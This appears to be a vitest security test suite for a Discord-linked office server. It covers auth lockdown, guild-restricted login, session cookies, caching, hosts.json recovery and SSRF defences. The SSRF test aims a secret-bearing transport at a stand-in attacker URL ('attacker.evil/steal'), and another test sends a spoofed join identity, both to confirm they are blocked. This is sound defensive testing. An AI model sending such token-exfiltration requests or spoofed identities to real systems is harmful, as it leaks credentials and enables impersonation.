import fs from "node:fs";
import http from "node:http";
import os from "node:os";
import path from "node:path";
import WebSocket from "ws";
import { afterEach, describe, expect, it, vi } from "vitest";
import { DirectT3Transport } from "@t3-office/t3-bridge";
import { buildSessionCookieHeader, extractSessionTokenFromRequest } from "./discord/auth.js";
import { HostStore } from "./hostStore.js";
import { startOfficeServer } from "./index.js";
const nativeFetch = globalThis.fetch;
const cleanups = [];
afterEach(async () => {
    vi.unstubAllGlobals();
    while (cleanups.length > 0) {
        const fn = cleanups.pop();
        await fn();
    }
});
describe("T3 Office security lockdown & durability", () => {
    it("blocks unauthenticated /mcp, /ws/room, /ws/tunnel, and /api/* and locks login strictly to bot guilds", async () => {
        const office = await startOfficeServer({
            port: 0,
            host: "127.0.0.1",
            discordClientId: "app-id",
            discordClientSecret: "app-secret-123",
            discordGuildId: "guild-allowed",
            requireDiscordAuth: true,
        });
        cleanups.push(() => office.close());
        const base = `http://127.0.0.1:${office.port}`;
        const mcpPing = await nativeFetch(`${base}/mcp`, {
            method: "POST",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify({ jsonrpc: "2.0", id: 1, method: "ping" }),
        });
        expect(mcpPing.status).toBe(401);
        expect((await nativeFetch(`${base}/api/vakhter/status`)).status).toBe(401);
        expect((await nativeFetch(`${base}/api/connector.mjs`)).status).toBe(401);
        expect((await nativeFetch(`${base}/api/hosts/any/asset?path=/api/assets/x`)).status).toBe(401);
        const unauthWsStatus = await new Promise((resolve) => {
            const ws = new WebSocket(`ws://127.0.0.1:${office.port}/ws/room`);
            ws.on("unexpected-response", (_req, res) => {
                resolve(res.statusCode ?? 0);
            });
            ws.on("open", () => {
                ws.close();
                resolve(101);
            });
        });
        expect(unauthWsStatus).toBe(401);
        const tunnelStatus = await new Promise((resolve) => {
            const ws = new WebSocket(`ws://127.0.0.1:${office.port}/ws/tunnel`);
            ws.on("unexpected-response", (_req, res) => {
                resolve(res.statusCode ?? 0);
            });
            ws.on("open", () => {
                ws.close();
                resolve(101);
            });
        });
        expect(tunnelStatus).toBe(403);
        vi.stubGlobal("fetch", async (input, init) => {
            const url = typeof input === "string" ? input : input.toString();
            if (url === "https://discord.com/api/oauth2/token") {
                const body = String(init?.body ?? "");
                const token = body.includes("code=outsider") ? "tok-outsider" : "tok-member";
                return Response.json({ access_token: token });
            }
            if (url === "https://discord.com/api/v10/users/@me") {
                const auth = init?.headers?.Authorization ?? "";
                return auth.includes("tok-outsider")
                    ? Response.json({ id: "999", username: "Outsider" })
                    : Response.json({ id: "777", global_name: "RealMember", username: "realmember" });
            }
            if (url === "https://discord.com/api/v10/users/@me/guilds") {
                const auth = init?.headers?.Authorization ?? "";
                return auth.includes("tok-outsider")
                    ? Response.json([{ id: "guild-other" }])
                    : Response.json([{ id: "guild-allowed" }]);
            }
            return nativeFetch(input, init);
        });
        const outsiderRes = await nativeFetch(`${base}/api/discord/token`, {
            method: "POST",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify({ code: "outsider" }),
        });
        expect(outsiderRes.status).toBe(403);
        const memberRes = await nativeFetch(`${base}/api/discord/token`, {
            method: "POST",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify({ code: "member" }),
        });
        expect(memberRes.status).toBe(200);
        const memberJson = (await memberRes.json());
        expect(typeof memberJson.sessionToken).toBe("string");
        const authedStatus = await nativeFetch(`${base}/api/vakhter/status?token=${encodeURIComponent(memberJson.sessionToken)}`);
        expect(authedStatus.status).toBe(200);
        const spoofed = JSON.stringify({ type: "join", name: "SpoofedOwner", externalUserId: "discord:111111" });
        const room = `ws://127.0.0.1:${office.port}/ws/room?token=${encodeURIComponent(memberJson.sessionToken)}`;
        for (const [url, firstMessage] of [[room, spoofed], [`${room}&join=${encodeURIComponent(spoofed)}`, null]]) {
            const welcome = await new Promise((resolve, reject) => {
                const ws = new WebSocket(url);
                ws.on("open", () => firstMessage && ws.send(firstMessage));
                ws.on("message", (raw) => {
                    const msg = JSON.parse(raw.toString());
                    if (msg.type !== "welcome")
                        return;
                    ws.close();
                    resolve(msg);
                });
                ws.on("error", reject);
            });
            expect(welcome.selfId).toBe("u:discord:777");
            expect(welcome.avatars.find((a) => a.id === "u:discord:777")?.name).toBe("RealMember");
        }
    });
    it("keeps the session inside Discord's iframe and prefers the token of the current sign-in", () => {
        expect(buildSessionCookieHeader("fresh", true)).toMatch(/SameSite=None; Partitioned/);
        expect(buildSessionCookieHeader("fresh", false)).not.toContain("Partitioned");
        const req = { headers: { cookie: "t3_office_session=previous-account" } };
        expect(extractSessionTokenFromRequest(req, new URL("http://office/ws/room?token=fresh"))).toBe("fresh");
        expect(extractSessionTokenFromRequest(req, new URL("http://office/ws/room"))).toBe("previous-account");
    });
    it("answers 404 for a chunk that a newer build replaced instead of caching the page under its name", async () => {
        const staticWebDir = fs.mkdtempSync(path.join(os.tmpdir(), "t3-office-web-"));
        cleanups.push(() => fs.rmSync(staticWebDir, { recursive: true, force: true }));
        fs.writeFileSync(path.join(staticWebDir, "index.html"), "<!doctype html>");
        const office = await startOfficeServer({ port: 0, host: "127.0.0.1", staticWebDir });
        cleanups.push(() => office.close());
        const base = `http://127.0.0.1:${office.port}`;
        const replaced = await nativeFetch(`${base}/assets/index-old.js`);
        expect(replaced.status).toBe(404);
        expect(replaced.headers.get("cache-control")).toBe("no-store");
        expect((await nativeFetch(`${base}/some/room`)).status).toBe(200);
    });
    it("lets browsers keep versioned models, textures and sounds for good, and asks again for unversioned ones", async () => {
        const staticWebDir = fs.mkdtempSync(path.join(os.tmpdir(), "t3-office-web-"));
        cleanups.push(() => fs.rmSync(staticWebDir, { recursive: true, force: true }));
        const files = ["models/desk.glb", "textures/thumbs.webp", "sounds/vinyl/lofi.ogg"];
        for (const file of files) {
            fs.mkdirSync(path.dirname(path.join(staticWebDir, file)), { recursive: true });
            fs.writeFileSync(path.join(staticWebDir, file), "bytes");
        }
        const office = await startOfficeServer({ port: 0, host: "127.0.0.1", staticWebDir });
        cleanups.push(() => office.close());
        const cachingOf = async (file) => (await nativeFetch(`http://127.0.0.1:${office.port}/${file}`)).headers.get("cache-control");
        for (const file of files) {
            expect(await cachingOf(`${file}?v=1`)).toBe("public, max-age=31536000, immutable");
            expect(await cachingOf(file)).toBe("public, max-age=300");
        }
    });
    it("prevents T3 token SSRF theft in DirectT3Transport and survives malformed GET // requests", async () => {
        const transport = new DirectT3Transport("https://t3-owner.example.com", "super-secret-token");
        await expect(transport.request("GET", "https://attacker.evil/steal", {})).rejects.toThrow(/Cross-origin/i);
        await expect(transport.request("GET", "//attacker.evil/steal", {})).rejects.toThrow(/Invalid T3 request path/i);
        const office = await startOfficeServer({ port: 0, host: "127.0.0.1" });
        cleanups.push(() => office.close());
        const status = await new Promise((resolve, reject) => {
            const req = http.request({ host: "127.0.0.1", port: office.port, method: "GET", path: "//" }, (res) => {
                res.resume();
                resolve(res.statusCode ?? 0);
            });
            req.on("error", reject);
            req.end();
        });
        expect(status).toBe(400);
        const healthAfter = await nativeFetch(`http://127.0.0.1:${office.port}/api/health`);
        expect(healthAfter.status).toBe(200);
    });
    it("backs up corrupt hosts.json, recovers from .bak, and refuses to overwrite corrupt state with empty data", () => {
        const dir = fs.mkdtempSync(path.join(os.tmpdir(), "t3-office-store-"));
        cleanups.push(() => fs.rmSync(dir, { recursive: true, force: true }));
        const file = path.join(dir, "hosts.json");
        const store = new HostStore(file);
        const goodState = {
            hosts: [
                {
                    id: "h1",
                    name: "PC",
                    ownerName: "Alice",
                    ownerUserId: "u:discord:1",
                    baseUrl: "https://t3.example.com",
                    token: "tok",
                    mcpToken: null,
                },
            ],
            pinnedThreads: [{ hostId: "h1", threadId: "t1" }],
            unlockedThreads: [],
            privateThreads: [],
            furniture: [],
            archivedRooms: [],
            roomSlots: {},
            cubicleSeats: {},
        };
        store.save(goodState);
        store.save(goodState);
        expect(fs.existsSync(`${file}.bak`)).toBe(true);
        fs.writeFileSync(file, "{corrupt json", "utf8");
        const recovered = store.load();
        expect(recovered.hosts.length).toBe(1);
        expect(recovered.pinnedThreads).toEqual([{ hostId: "h1", threadId: "t1" }]);
        fs.rmSync(`${file}.bak`, { force: true });
        fs.writeFileSync(file, "{corrupt again", "utf8");
        const failed = store.load();
        expect(failed.hosts).toEqual([]);
        store.save({
            hosts: [],
            pinnedThreads: [],
            unlockedThreads: [],
            privateThreads: [],
            furniture: [],
            archivedRooms: [],
            roomSlots: {},
            cubicleSeats: {},
        });
        expect(fs.readFileSync(file, "utf8")).toBe("{corrupt again");
    });
});
